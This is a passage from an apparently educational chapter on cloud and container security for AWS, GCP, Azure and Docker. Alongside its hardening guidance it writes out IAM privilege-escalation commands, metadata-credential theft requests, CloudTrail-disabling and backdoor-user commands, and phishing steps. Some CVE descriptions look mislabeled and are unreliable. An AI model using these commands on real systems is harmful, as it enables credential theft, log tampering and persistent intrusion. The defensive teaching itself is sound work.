# Chapter 12: Cloud Security — AWS, GCP, Azure, Containers, and Kubernetes

> **Masterclass Level:** Senior Security Engineer / Cloud Security Architect  
> **Prerequisites:** Networking fundamentals, Linux basics, basic cloud familiarity  
> **Tools Covered:** AWS CLI, Pacu, PMapper, enumerate-iam, Trivy, Falco, kubectl, Certipy (cross-platform), impacket

---

## 12.1 The Cloud Security Mindset

### Plain English First

Think of the cloud like renting an apartment. The building owner (AWS/GCP/Azure) is responsible for the physical structure — the walls, the electrical wiring, the elevators. But what you put inside the apartment, whether you leave the front door unlocked, who you give keys to, and whether you install a smoke detector — that is entirely your responsibility. This is the **Shared Responsibility Model**, and it is the foundational concept behind every cloud security conversation.

The vast majority of cloud breaches — Capital One, Twitch, Toyota, dozens more — were not caused by AWS or Google or Microsoft failing. They were caused by customers misconfiguring their own resources. A public S3 bucket here. An overly permissive IAM role there. An unpatched OS on an EC2 instance. The cloud provider did exactly what they promised. The customer just left the door wide open.

Here is what is fundamentally different about cloud security compared to traditional on-premises security:

**1. Identity IS the Perimeter**  
In the old world, you protected a network perimeter. If you were inside the firewall, you were trusted. In the cloud, there is no perimeter. An IAM role in Singapore can talk to an S3 bucket in Ireland. A Lambda function can call any AWS API globally. The only thing standing between your data and the world is whether the identity making the request has permission to do so. If an attacker steals AWS credentials, they do not need to be on your network. They can attack you from a coffee shop.

**2. Everything is API-Driven**  
Creating a server, adding a firewall rule, reading a database backup — all of these happen via API calls. Every action is logged. Every action can be automated. And every action can be weaponized if an attacker has the right credentials. There is no "sneaking in through the back door" — everything goes through the control plane API.

**3. Dynamic and Ephemeral Resources**  
In a traditional data center, servers live for years. In the cloud, a Lambda function might live for 300 milliseconds. Auto-scaling groups spin up and tear down instances constantly. This makes traditional security approaches (agents on every machine, long-lived network monitoring) much harder to apply.

**4. The Metadata API — A Unique Attack Surface**  
Every major cloud provider exposes a special HTTP endpoint from within virtual machines: `http://169.254.169.254/`. This endpoint tells the VM about itself — what region it's in, what IAM role it's running as, and (critically) what temporary credentials it can use to call cloud APIs. If an attacker can make your application make HTTP requests to this address (via Server-Side Request Forgery), they can steal cloud credentials without ever touching your network perimeter. This single attack vector has been responsible for some of the largest cloud breaches in history.

### Technical Depth

```
SHARED RESPONSIBILITY MODEL — AWS Example

AWS Responsible For:                    Customer Responsible For:
┌─────────────────────────────┐        ┌─────────────────────────────┐
│ Physical data centers        │        │ IAM users, roles, policies   │
│ Hardware (servers, storage)  │        │ Security Groups / NACLs      │
│ Network infrastructure       │        │ OS patching (EC2)            │
│ Hypervisor (Nitro)          │        │ Data encryption (KMS)        │
│ Managed service availability │        │ Application security          │
│ (S3 durability 99.999999999%)│        │ Network configuration         │
└─────────────────────────────┘        │ Logging and monitoring        │
                                        │ Incident response             │
                                        └─────────────────────────────┘

For MANAGED services (RDS, Lambda, DynamoDB):
  AWS also handles: OS patching, runtime updates, network hardening
  Customer still handles: who can ACCESS the service, data inside it
```

**Cloud Attack Surface Map:**

```
CLOUD ATTACK SURFACES

Internet ──────────► Web Application (SSRF) ──────► Metadata API (169.254.169.254)
                                                              │
                                                              ▼
Git Repository ────► Exposed Credentials ──────────► AWS/GCP/Azure APIs
                                                              │
Misconfiguration ──► Public S3 / GCS Bucket ───────► Sensitive Data
                                                              │
Supply Chain ──────► Malicious Container Image ────► Compromised Workload
                                                              │
Insider Threat ────► Overprivileged IAM Role ──────► Data Exfiltration
```

---

## 12.2 AWS Security Deep Dive

### IAM (Identity and Access Management)

#### Plain English

AWS IAM is the bouncer at the door of every AWS service. Want to read an S3 file? IAM says yes or no. Want to spin up an EC2 instance? IAM says yes or no. Want to delete a database? IAM says yes or no.

IAM has four main building blocks:

- **Users**: A person or application with a fixed identity and long-lived credentials (access key + secret). Think of this as an employee ID card.
- **Groups**: A collection of users who share the same permissions. "Developers" group, "Finance" group, "Admins" group.
- **Roles**: A temporary identity that can be assumed by a user, an EC2 instance, a Lambda function, or even another AWS account. When you assume a role, you get temporary credentials that expire. This is the preferred way to grant permissions to services.
- **Policies**: JSON documents that define what is allowed or denied. Attached to users, groups, or roles.

#### Technical Depth

**Policy Structure — Deep Dive:**

```json
{
  "Version": "2012-10-17",
  "Statement": [
    {
      "Sid": "AllowS3BucketAccess",
      "Effect": "Allow",
      "Action": [
        "s3:GetObject",
        "s3:PutObject",
        "s3:DeleteObject"
      ],
      "Resource": [
        "arn:aws:s3:::mybucket",
        "arn:aws:s3:::mybucket/*"
      ],
      "Condition": {
        "IpAddress": {
          "aws:SourceIp": "203.0.113.0/24"
        },
        "Bool": {
          "aws:SecureTransport": "true"
        },
        "StringEquals": {
          "aws:RequestedRegion": "us-east-1"
        }
      }
    },
    {
      "Sid": "DenyDeleteInProduction",
      "Effect": "Deny",
      "Action": "s3:DeleteObject",
      "Resource": "arn:aws:s3:::production-bucket/*",
      "Condition": {
        "StringNotEquals": {
          "aws:PrincipalTag/Role": "DataEngineer"
        }
      }
    }
  ]
}
```

**Policy Evaluation Logic:**

```
Is there an EXPLICIT DENY in any policy?
  YES ──────────────────────────────────► DENY (game over, nothing overrides this)
  NO
    │
    ▼
Is there an EXPLICIT ALLOW?
  YES ──────────────────────────────────► ALLOW
  NO
    │
    ▼
IMPLICIT DENY (default behavior — deny everything not explicitly allowed)

Types of Policies (evaluated together):
  1. Service Control Policies (SCPs)     — AWS Organizations, org-wide guardrails
  2. Resource-based policies             — on the resource itself (S3 bucket policy)
  3. Identity-based policies             — attached to IAM entity
  4. Permission boundaries               — max permissions an entity can ever have
  5. Session policies                    — passed during AssumeRole
  6. VPC endpoint policies               — for VPC endpoint access
```

**The Principle of Least Privilege — What It Actually Means:**

Most organizations say they follow least privilege. Almost none actually do. Here is what it requires:
- Define exactly what API actions a role needs (not `s3:*`, but `s3:GetObject` on a specific bucket)
- Define exactly which resources (not `*`, but specific ARNs)
- Apply conditions (only from specific IPs, only over HTTPS, only in specific regions)
- Review and revoke unused permissions quarterly (AWS Access Advisor shows last used date)
- Prefer roles over users; prefer temporary credentials over long-lived access keys

---

### IAM Vulnerabilities and Privilege Escalation

#### Plain English

Privilege escalation in AWS IAM is about finding a chain of permissions that lets you go from "limited access" to "full admin access." It is not always obvious. Sometimes you cannot directly give yourself admin rights, but you CAN create a Lambda function that runs as an admin role. Or you CAN create a new version of an IAM policy that includes admin rights. There are over 20 documented paths.

#### Technical Depth

**Top IAM Privilege Escalation Paths:**

```
PATH 1: iam:CreatePolicyVersion
  Current policy has limited access.
  You have iam:CreatePolicyVersion permission.
  → Create new version of your own policy with "Action":"*" "Resource":"*"
  → Set it as default version
  → You now have full admin

  Commands:
  aws iam create-policy-version \
    --policy-arn arn:aws:iam::123456789:policy/MyPolicy \
    --policy-document file://admin_policy.json \
    --set-as-default

PATH 2: iam:AttachUserPolicy (or AttachRolePolicy, AttachGroupPolicy)
  → Attach AWS managed AdministratorAccess policy to yourself
  aws iam attach-user-policy \
    --user-name your-username \
    --policy-arn arn:aws:iam::aws:policy/AdministratorAccess

PATH 3: iam:PassRole + ec2:RunInstances
  → Launch EC2 instance with an admin IAM role as instance profile
  → SSH into instance → curl metadata API → steal admin credentials
  aws ec2 run-instances --image-id ami-xxx --instance-type t2.micro \
    --iam-instance-profile Name=AdminRole \
    --key-name mykey --subnet-id subnet-xxx

PATH 4: lambda:CreateFunction + lambda:InvokeFunction + iam:PassRole
  → Create Lambda function with admin role
  → Lambda code: import boto3; iam = boto3.client('iam'); iam.attach_user_policy(...)
  → Invoke function → your user now has admin policy attached

PATH 5: iam:UpdateAssumeRolePolicy (Trust Policy Editing)
  → Modify an admin role's trust policy to allow your user to assume it
  aws iam update-assume-role-policy --role-name AdminRole \
    --policy-document '{"Version":"2012-10-17","Statement":[{"Effect":"Allow",
    "Principal":{"AWS":"arn:aws:iam::123456789:user/hacker"},"Action":"sts:AssumeRole"}]}'
  → aws sts assume-role --role-arn arn:aws:iam::123456789:role/AdminRole --role-session-name pwned
```

**Tools for IAM Enumeration and Escalation:**

```bash
# enumerate-iam: brute-force what API calls your credentials can make
git clone https://github.com/andresriancho/enumerate-iam
python3 enumerate-iam.py --access-key AKIA... --secret-key xxx

# Pacu: AWS exploitation framework (like Metasploit for AWS)
# modules include: iam__privesc_scan, iam__bruteforce_permissions, s3__bucket_finder
pip3 install pacu
pacu
> import_keys --access-key-id AKIA... --secret-access-key xxx
> run iam__privesc_scan
> run iam__enum_permissions

# PMapper: maps IAM permissions as a graph to find privilege escalation paths
pip3 install principalmapper
pmapper --profile target-profile graph create
pmapper --profile target-profile analysis --output-type text
pmapper --profile target-profile query "preset privesc"
```

**CVE Reference:**
- CVE-2022-25165 (AWS VPN Client): privilege escalation via SSRF to metadata API
- CVE-2021-22555 (container escapes): multiple container runtime CVEs that can lead to cloud credential theft

---

### AWS Credential Types and Storage

```
CREDENTIAL TYPE       STORAGE LOCATION                    LIFETIME        RISK
─────────────────────────────────────────────────────────────────────────────────
Long-term access key  ~/.aws/credentials or env vars      Permanent       HIGH
                      (AKIAIOSFODNN7EXAMPLE format)

Temporary STS creds   Memory / environment                 15min - 36hrs   MEDIUM
                      (ASIA... format — note: ASIA vs AKIA)

Instance profile      http://169.254.169.254/latest/       ~1 hour         MEDIUM
                      meta-data/iam/security-credentials/  (auto-renewed)
                      [ROLE_NAME]

ECS task credentials  http://169.254.170.2$               ~1 hour         MEDIUM
                      AWS_CONTAINER_CREDENTIALS_RELATIVE_URI (auto-renewed)

Lambda credentials    AWS_ACCESS_KEY_ID env var            Function        MEDIUM
                      AWS_SECRET_ACCESS_KEY env var        lifetime
                      AWS_SESSION_TOKEN env var
```

**Finding Exposed Credentials:**

```bash
# Search GitHub for exposed AWS keys (real attacker TTPs)
# GitHub dorking:
"AKIA" extension:py
"aws_access_key_id" "aws_secret_access_key" filename:.env
"amazonaws.com" "secret_access_key" filename:*.json

# TruffleHog: scan git repos for secrets
trufflehog git https://github.com/target/repo --only-verified

# GitLeaks: scan for hardcoded secrets
gitleaks detect --source . --verbose

# Verify if credentials are valid:
aws sts get-caller-identity --profile suspected-leaked
# Returns: Account ID, User ARN, User ID
# If it returns data → credentials are LIVE
```

---

### Metadata API Exploitation — SSRF to Cloud Credentials

#### Plain English

The Instance Metadata Service (IMDS) is like a vending machine that every EC2 instance can query. It dispenses information about the instance: its hostname, its region, its security group, and most importantly — its temporary IAM credentials. The problem is that this vending machine is accessible via a plain HTTP request to `http://169.254.169.254/`. If your web application can be tricked into making HTTP requests to arbitrary URLs (Server-Side Request Forgery), and the application runs on EC2, an attacker can make your app call the metadata URL and then relay the credentials back.

IMDSv2 was introduced to fix this. It requires a two-step process: first, make a PUT request to get a token, then use that token for all subsequent requests. This breaks most SSRF attacks because typical SSRF vulnerabilities only support GET requests.

#### Technical Depth

```
IMDSv1 ATTACK CHAIN (Vulnerable):

Attacker                    Target Web App                  AWS IMDS
   │                               │                            │
   │── GET /page?url=              │                            │
   │   http://169.254.169.254/     │                            │
   │   latest/meta-data/           │──── GET /latest/meta-data/ ─►│
   │   iam/security-credentials/   │                            │
   │                               │◄── 200: "AdminRole"  ──────│
   │◄── 200: "AdminRole" ──────────│                            │
   │                               │                            │
   │── GET /page?url=              │                            │
   │   http://169.254.169.254/     │──── GET .../AdminRole ──────►│
   │   .../AdminRole               │                            │
   │                               │◄── 200: {                 │
   │◄── 200: {                     │    "AccessKeyId": "ASIA..",│
   │    "AccessKeyId": "ASIA...",  │    "SecretAccessKey": ".", │
   │    "SecretAccessKey": "...",  │    "Token": "..."          │
   │    "Token": "..."             │    }                       │
   │    }                          │                            │

IMDSv2 (Mitigated):
   Step 1: PUT request to get session token (SSRF usually only does GET)
   TOKEN=$(curl -s -X PUT \
     -H "X-aws-ec2-metadata-token-ttl-seconds: 21600" \
     "http://169.254.169.254/latest/api/token")

   Step 2: Use token for all metadata requests
   curl -s -H "X-aws-ec2-metadata-token: $TOKEN" \
     "http://169.254.169.254/latest/meta-data/iam/security-credentials/"

   Why this stops SSRF:
   - SSRF vulnerabilities rarely support PUT requests
   - SSRF vulnerabilities rarely allow custom headers (X-aws-ec2-metadata-token)
   - Even if they do, the token is tied to the specific instance
```

**Forcing IMDSv2 (should be mandatory):**

```bash
# At instance launch time:
aws ec2 modify-instance-metadata-options \
  --instance-id i-xxx \
  --http-tokens required \
  --http-endpoint enabled

# Via Terraform:
resource "aws_instance" "web" {
  metadata_options {
    http_tokens               = "required"   # Force IMDSv2
    http_endpoint             = "enabled"
    http_put_response_hop_limit = 1          # Limit to local instance only (blocks containers)
  }
}

# Org-wide SCP to require IMDSv2:
{
  "Effect": "Deny",
  "Action": "ec2:RunInstances",
  "Resource": "arn:aws:ec2:*:*:instance/*",
  "Condition": {
    "StringNotEquals": {
      "ec2:MetadataHttpTokens": "required"
    }
  }
}
```

**Real-World CVE: Capital One Breach (2019)**
- CVE: Not a single CVE — it was a misconfiguration chain
- Attack: SSRF vulnerability in a WAF running on EC2 → hit metadata API (IMDSv1) → obtained IAM role credentials with s3:GetObject on 700+ S3 buckets → exfiltrated 100 million customer records
- Cost: $80 million fine + $190 million class action settlement
- Lesson: IMDSv2 + least-privilege IAM roles would have prevented or severely limited this breach

---

### AWS S3 Security

#### Plain English

S3 buckets are object storage — like a giant hard drive in the cloud. The problem is that there are multiple overlapping systems for controlling access (bucket policies, ACLs, public access settings), and they interact in confusing ways. Many breaches happen because someone enables "public access" thinking it only affects their own team, not realizing it makes data available to the entire internet.

#### Technical Depth

```
S3 ACCESS CONTROL LAYERS (evaluated top-to-bottom):

Layer 1: Block Public Access (Account-level and Bucket-level)
  ┌─────────────────────────────────────────────────────────────┐
  │ BlockPublicAcls         │ Blocks new public ACLs             │
  │ IgnorePublicAcls        │ Ignores ALL existing public ACLs   │
  │ BlockPublicPolicy       │ Blocks new public bucket policies   │
  │ RestrictPublicBuckets   │ Restricts access to public policies │
  └─────────────────────────────────────────────────────────────┘
  → Enable ALL FOUR. This is your nuclear option. Do it by default.

Layer 2: Bucket Policy (Resource-based policy)
  → JSON policy attached to the bucket itself
  → Can grant access to specific IAM users, other AWS accounts, public

Layer 3: ACLs (Legacy — avoid these)
  → Object-level grants
  → Confusing, deprecated model, causes accidental public exposure

Layer 4: IAM Identity Policy
  → What the requesting IAM entity is allowed to do
```

**S3 Bucket Enumeration (Attacker Perspective):**

```bash
# Find public buckets by guessing names (common technique):
aws s3 ls s3://company-name-backup --no-sign-request
aws s3 ls s3://company-name-logs --no-sign-request
aws s3 ls s3://company-name-dev --no-sign-request
aws s3 ls s3://company-name-prod --no-sign-request

# Tools for bulk enumeration:
# S3Scanner (cross-platform Python):
pip3 install s3scanner
s3scanner scan --buckets-file company_names.txt

# AWSBucketDump:
python3 AWSBucketDump.py -D -l bucket_list.txt -g interesting_files.txt

# Real attack data: https://grayhatwarfare.com (search engine for public S3 buckets)
```

**S3 Security Hardening Checklist:**

```bash
# 1. Enable Block Public Access at account level:
aws s3control put-public-access-block \
  --account-id 123456789 \
  --public-access-block-configuration \
    BlockPublicAcls=true,IgnorePublicAcls=true,BlockPublicPolicy=true,RestrictPublicBuckets=true

# 2. Enable server-side encryption (SSE-KMS):
aws s3api put-bucket-encryption --bucket mybucket \
  --server-side-encryption-configuration '{
    "Rules":[{"ApplyServerSideEncryptionByDefault":
      {"SSEAlgorithm":"aws:kms","KMSMasterKeyID":"arn:aws:kms:..."}}]}'

# 3. Enable S3 access logging:
aws s3api put-bucket-logging --bucket mybucket \
  --bucket-logging-status '{"LoggingEnabled":{"TargetBucket":"my-log-bucket","TargetPrefix":"s3-logs/"}}'

# 4. Enable versioning (protect against ransomware / accidental deletion):
aws s3api put-bucket-versioning --bucket mybucket \
  --versioning-configuration Status=Enabled

# 5. Require HTTPS only (bucket policy):
{
  "Effect": "Deny",
  "Principal": "*",
  "Action": "s3:*",
  "Resource": ["arn:aws:s3:::mybucket", "arn:aws:s3:::mybucket/*"],
  "Condition": {"Bool": {"aws:SecureTransport": "false"}}
}
```

---

### AWS CloudTrail, GuardDuty, and Logging

#### Plain English

CloudTrail is like a security camera system for your entire AWS account. Every API call — who made it, from what IP, at what time, with what parameters — is recorded. If someone deletes a database, CloudTrail has it. If someone creates a backdoor IAM user at 3 AM, CloudTrail has it.

GuardDuty is an AI-powered security analyst that watches CloudTrail, VPC Flow Logs, and DNS logs in real time and alerts you to suspicious behavior. It knows that if an IAM user who normally works from New York suddenly makes API calls from a Tor exit node, something is wrong.

#### Technical Depth

```
CLOUDTRAIL LOG STRUCTURE — What Every Entry Contains:

{
  "eventTime": "2024-01-15T02:34:56Z",
  "eventName": "GetObject",           -- What happened
  "eventSource": "s3.amazonaws.com",  -- Which service
  "awsRegion": "us-east-1",
  "sourceIPAddress": "198.51.100.1",  -- Attacker's IP
  "userAgent": "Boto3/1.24.0",        -- How (SDK, console, CLI)
  "userIdentity": {
    "type": "IAMUser",
    "principalId": "AIDA...",
    "arn": "arn:aws:iam::123:user/hacker",  -- WHO
    "accountId": "123456789"
  },
  "requestParameters": {
    "bucketName": "sensitive-data-bucket",
    "key": "customer_ssn_2024.csv"     -- WHAT they accessed
  },
  "responseElements": null,
  "errorCode": null,                   -- null = success
  "errorMessage": null
}
```

**Attacker Anti-Forensics Against CloudTrail:**

```bash
# What attackers do FIRST after getting credentials:
aws cloudtrail describe-trails           # Find trail names
aws cloudtrail get-trail-status --name myTrail  # Check if it's logging
aws cloudtrail stop-logging --name myTrail      # ATTACK: disable logging
aws cloudtrail delete-trail --name myTrail      # ATTACK: delete trail

# Detection: CloudWatch alarm on CloudTrail changes
# CloudWatch metric filter:
{
  "filterPattern": "{ ($.eventName = DeleteTrail) ||
                     ($.eventName = StopLogging) ||
                     ($.eventName = UpdateTrail) }"
}
```

**GuardDuty Finding Types (Critical Ones):**

```
FINDING                                          MEANING
──────────────────────────────────────────────────────────────────────────────
UnauthorizedAccess:IAMUser/TorIPCaller           Credentials used from Tor
UnauthorizedAccess:IAMUser/ConsoleLoginSuccess.B Console login from suspicious IP
Recon:IAMUser/UserPermissions                    Attacker enumerating their permissions
PrivilegeEscalation:IAMUser/AdministrativePermissions  Privilege escalation attempt
Impact:S3/AnomalousBehavior                      Unusual S3 access pattern
CryptoCurrency:EC2/BitcoinTool.B                 Crypto mining on EC2
Backdoor:EC2/C&CActivity.B                       EC2 communicating with known C2 server
Exfiltration:S3/AnomalousBehavior                Large data download from S3
```

---

### AWS Attack Scenarios — End-to-End

```
ATTACK CHAIN 1: SSRF → Credentials → Account Takeover

Phase 1: Reconnaissance
  → Target: startup.com (running on AWS, visible from job posts)
  → Find SSRF: POST /api/preview with {"url": "http://internal-service/"}
  → Test SSRF: {"url": "http://169.254.169.254/"}  → returns "1.0\n2007-01-19\n..."

Phase 2: Credential Theft
  → {"url": "http://169.254.169.254/latest/meta-data/iam/security-credentials/"}
  → Response: "AppServerRole"
  → {"url": "http://169.254.169.254/latest/meta-data/iam/security-credentials/AppServerRole"}
  → Response: AccessKeyId, SecretAccessKey, Token (valid ~1 hour)

Phase 3: Enumeration
  → export AWS_ACCESS_KEY_ID=ASIA...
  → export AWS_SECRET_ACCESS_KEY=...
  → export AWS_SESSION_TOKEN=...
  → aws sts get-caller-identity  → Account 123456789, Role: AppServerRole
  → python3 enumerate-iam.py --access-key ... --secret-key ... --session-token ...
  → Finds: s3:ListAllMyBuckets, iam:ListRoles, ec2:DescribeInstances

Phase 4: Escalation
  → aws iam list-roles → finds AdminRole with PassRole from any EC2
  → aws ec2 run-instances --iam-instance-profile Name=AdminRole ...
  → SSH to new instance → curl metadata → AdminRole credentials
  → Full account access

Phase 5: Impact
  → aws s3 ls (list all buckets) → 47 buckets
  → aws s3 sync s3://backups-bucket . (download all data)
  → aws rds describe-db-instances → find databases
  → aws secretsmanager list-secrets → find API keys, passwords
```

```
ATTACK CHAIN 2: Exposed Access Keys → Persistence

Phase 1: Discovery
  → GitHub search: "AKIA" "amazonaws.com" org:target-company
  → Find: config.py committed 6 months ago with hardcoded AKID/SECRET
  → Test: aws sts get-caller-identity → still valid (nobody noticed)

Phase 2: Enumeration and Escalation
  → User has: s3:*, cloudformation:*, iam:PassRole
  → CloudFormation + PassRole = code execution as any role
  → Create CFN stack with resource that runs as AdminRole
  → Stack creates IAM user with admin policy

Phase 3: Persistence (even if keys are rotated)
  → Create new IAM user: aws iam create-user --user-name backup-svc
  → Create access key: aws iam create-access-key --user-name backup-svc
  → Attach admin policy to new user
  → Even if original keys are rotated, new backdoor account persists
```

```
ATTACK CHAIN 3: Public S3 → Internal Tooling → Code Execution

Phase 1: S3 Discovery
  → s3scanner finds: company-deploy-scripts (public)
  → Contains: deploy.sh, terraform.tfvars, .env files
  → .env contains: DATABASE_URL, REDIS_URL, DATADOG_API_KEY, GITHUB_TOKEN

Phase 2: Lateral Movement via GitHub Token
  → GITHUB_TOKEN has write access to private repos
  → Inject malicious code into deployment scripts
  → Next deployment runs attacker's code in production environment

Phase 3: Runtime Compromise
  → Malicious code exfiltrates ECS task credentials
  → ECS task has access to RDS, ElasticSearch, S3
  → Full database access without ever touching AWS console
```

---

## 12.3 GCP Security Deep Dive

### GCP IAM and Resource Hierarchy

#### Plain English

Google Cloud IAM works similarly to AWS IAM but has some important differences. The most important is the resource hierarchy: Organization → Folder → Project → Resource. Permissions granted at a higher level cascade down. If you give someone "Editor" on the Organization, they have editor rights on every project, folder, and resource in that organization.

GCP also has a concept called **Service Accounts** that is slightly different from AWS roles. Service accounts are themselves resources that can be granted permissions. If you have permission to impersonate a service account, you effectively have all of that service account's permissions. This creates interesting privilege escalation paths.

#### Technical Depth

```
GCP RESOURCE HIERARCHY AND POLICY INHERITANCE:

Organization (corp.com)
├── Policy: {"user:admin@corp.com": "roles/owner"}
│     ↓ INHERITS DOWN
├── Folder: Production
│   ├── Policy: {"group:devs@corp.com": "roles/viewer"}
│   │     ↓ INHERITS DOWN
│   ├── Project: prod-web-app
│   │   ├── Policy: {"serviceAccount:app@prod.iam.gsa.com": "roles/storage.objectViewer"}
│   │   └── Resources: Cloud Storage, Compute, Cloud SQL
│   └── Project: prod-database
└── Folder: Development
    └── Project: dev-environment
        └── Policy: {"user:developer@corp.com": "roles/editor"}

KEY RULE: Permissions ONLY flow DOWN. You can ADD permissions at a lower level,
but you CANNOT REMOVE permissions granted at a higher level.
```

**GCP Privilege Escalation Paths:**

```bash
# Path 1: iam.serviceAccountTokenCreator
# If you can create tokens for a service account, you ARE that service account
gcloud iam service-accounts get-iam-policy target@project.iam.gserviceaccount.com
# If you have tokenCreator on a high-privilege SA:
gcloud auth print-access-token --impersonate-service-account=admin@project.iam.gserviceaccount.com

# Path 2: Default Compute Engine Service Account
# By default, GCE instances get a service account with project Editor permissions
# Any code running on GCE can call the metadata API and get project-editor credentials
curl -H "Metadata-Flavor: Google" \
  "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token"

# Path 3: Service Account Key Creation
# iam.serviceAccountKeys.create → create long-lived JSON key for high-privilege SA
gcloud iam service-accounts keys create key.json \
  --iam-account=admin-sa@project.iam.gserviceaccount.com

# Path 4: cloudfunctions.functions.setIamPolicy
# Deploy a Cloud Function as a high-privilege service account
# Function code: exfiltrate metadata token to external server
```

**GCP Metadata API Exploitation:**

```bash
# Requires Metadata-Flavor: Google header (prevents simple SSRF)
# But sophisticated SSRF (with header injection) still works

# Get service account access token:
curl -s \
  -H "Metadata-Flavor: Google" \
  "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token"

# Response:
# {
#   "access_token": "ya29.c.c0AY_VpZj...",
#   "expires_in": 3599,
#   "token_type": "Bearer"
# }

# Use the token to call GCP APIs:
curl -H "Authorization: Bearer ya29.c.c0AY_VpZj..." \
  "https://cloudresourcemanager.googleapis.com/v1/projects"

# Full metadata dump:
curl -s -H "Metadata-Flavor: Google" \
  "http://metadata.google.internal/computeMetadata/v1/?recursive=true"
```

**GCP Security Hardening:**

```bash
# 1. Disable Compute Engine default service account auto-grant:
# In GCP Console: IAM → Service Accounts → Compute Engine default SA
# Remove the "Editor" role (replace with minimal required roles)

# 2. Disable service account key creation at org level:
gcloud org-policies set-policy disable-sa-key-creation-policy.yaml
# Policy: constraints/iam.disableServiceAccountKeyCreation

# 3. Workload Identity Federation (NO service account keys):
gcloud iam workload-identity-pools create "github-pool" \
  --location="global" \
  --description="GitHub Actions pool"

# 4. VPC Service Controls — create security perimeter:
# Even if credentials are stolen, API calls from outside the perimeter are denied
gcloud access-context-manager perimeters create my-perimeter \
  --policy=POLICY_ID \
  --title="Production Perimeter" \
  --resources=projects/PROD_PROJECT_NUMBER \
  --restricted-services=storage.googleapis.com,bigquery.googleapis.com

# 5. Cloud Asset Inventory + Security Command Center:
gcloud asset search-all-resources --scope=organizations/ORG_ID \
  --query="iamPolicy:allUsers"  # Find publicly accessible resources
```

---

## 12.4 Azure Security Deep Dive

### Azure Active Directory (Entra ID) and RBAC

#### Plain English

Azure's identity system is Microsoft Entra ID (formerly Azure Active Directory). Unlike AWS which has one IAM system, Azure's identity for cloud resources (Entra ID) is closely connected to on-premises Active Directory. This means cloud attacks and on-premises attacks can cross boundaries. Compromising an Azure VM might give you access to on-premises AD, and vice versa.

Azure Managed Identities are the equivalent of AWS IAM roles for EC2 — they let Azure resources (VMs, App Services, Functions) authenticate to other Azure services without needing credentials. When you need credentials in Azure, Managed Identities should almost always be your first choice.

#### Technical Depth

```
AZURE IDENTITY COMPONENTS:

Entra ID (Azure AD):
├── Users (humans)
├── Service Principals (applications/services)
├── Managed Identities
│   ├── System-assigned (tied to specific resource, deleted with resource)
│   └── User-assigned (independent lifecycle, can be shared across resources)
└── Groups

Azure RBAC Roles:
├── Built-in roles (70+ roles)
│   ├── Owner          → full access including role assignments
│   ├── Contributor    → full access except role assignments
│   ├── Reader         → read-only across everything
│   └── Service-specific: Storage Blob Data Reader, Key Vault Secrets User, etc.
└── Custom roles (define specific actions)

RBAC Scope Hierarchy:
Management Group
  └── Subscription
        └── Resource Group
              └── Individual Resource
(Permissions cascade down, just like GCP)
```

**Azure IMDS and Managed Identity Exploitation:**

```bash
# Azure IMDS endpoint (requires Metadata: true header):
curl -s -H "Metadata: true" \
  "http://169.254.169.254/metadata/instance?api-version=2021-02-01"

# Get managed identity access token:
curl -s -H "Metadata: true" \
  "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/"

# Response contains:
# access_token, client_id, expires_in, expires_on, resource, token_type

# Use token to enumerate Azure resources:
curl -s -H "Authorization: Bearer <token>" \
  "https://management.azure.com/subscriptions?api-version=2020-01-01"

# Get all resource groups:
curl -s -H "Authorization: Bearer <token>" \
  "https://management.azure.com/subscriptions/SUB_ID/resourcegroups?api-version=2021-04-01"
```

**Azure-Specific Attack Techniques:**

```bash
# Device Code Flow Phishing (OAuth credential theft):
# Attacker initiates device code flow → gets user_code (e.g., "ABCD-1234")
# Sends phishing email: "Visit https://microsoft.com/devicelogin and enter ABCD-1234"
# Victim authenticates → attacker's app receives access token
# Tool: TokenTactics, AADInternals

# ROADtools: Azure AD enumeration
pip3 install roadrecon
roadrecon gather -u user@corp.com -p password
roadrecon gui  # Opens web interface showing all Entra ID data

# AADInternals: Azure/M365 attack toolkit
Import-Module AADInternals
Get-AADIntAccessTokenForAzureCoreManagement  # Get token
Invoke-AADIntReconAsInsider  # Enumerate tenant
Get-AADIntUsers  # List all users
```

**Azure Storage Account Security:**

```bash
# Storage Account SAS Token (Shared Access Signature):
# Time-limited URL with embedded permissions
# If leaked (in git, logs, etc.) → direct data access until expiry

# Generate SAS token (legitimate use):
az storage blob generate-sas \
  --account-name mystorageaccount \
  --container-name mycontainer \
  --name myblob \
  --permissions r \
  --expiry 2024-12-31T23:59:59Z \
  --output tsv

# Attacker with SAS: direct download without any Azure credentials
curl "https://mystorageaccount.blob.core.windows.net/mycontainer/myblob?sv=...&sig=..."

# Defense: short expiry, IP restrictions, use Managed Identity instead
```

---

## 12.5 Container Security (Docker)

### Docker Security Architecture

#### Plain English

A Docker container is not a virtual machine. A VM has its own kernel. A container shares the host's kernel. This is why containers are fast and lightweight — but it also means they share that fundamental attack surface. If a container escape technique works, the attacker goes from "root inside the container" to "root on the host server."

The Docker daemon (`dockerd`) runs as root. The Unix socket file (`/var/run/docker.sock`) is the interface to control the daemon. If that socket is mounted inside a container — for legitimate reasons like a CI/CD agent or a monitoring tool — anyone who compromises that container can control Docker and escape to the host.

#### Technical Depth

```
DOCKER SECURITY ARCHITECTURE:

Host OS (Linux)
├── Linux Kernel
│   ├── Namespaces (isolation mechanism)
│   │   ├── PID namespace  → container processes can't see host PIDs
│   │   ├── NET namespace  → container has its own network stack
│   │   ├── MNT namespace  → container has its own filesystem view
│   │   ├── UTS namespace  → container has its own hostname
│   │   ├── IPC namespace  → isolated inter-process communication
│   │   └── USER namespace → (optional) map container root to unprivileged host user
│   ├── cgroups (resource limiting: CPU, memory, I/O)
│   └── LSM (Linux Security Modules)
│       ├── AppArmor → per-container MAC profiles
│       └── SELinux  → label-based mandatory access control
│
├── Docker Daemon (dockerd) [RUNS AS ROOT — primary attack surface]
│   └── /var/run/docker.sock [IF MOUNTED IN CONTAINER = HOST ROOT]
│
├── Container A (with seccomp + AppArmor + non-root user)
│   ├── App running as uid 1000
│   ├── Read-only filesystem
│   └── Limited capabilities (no CAP_NET_ADMIN, CAP_SYS_ADMIN, etc.)
│
└── Container B (DANGEROUS: privileged + socket mount)
    ├── --privileged: ALL capabilities, all devices, no MAC
    └── -v /var/run/docker.sock:/var/run/docker.sock
```

**Container Escape Techniques:**

```bash
# ESCAPE 1: Docker Socket Mounted Inside Container
# Check for socket inside container:
ls -la /var/run/docker.sock  # If this exists, you can escape

# Create a privileged container that mounts host root:
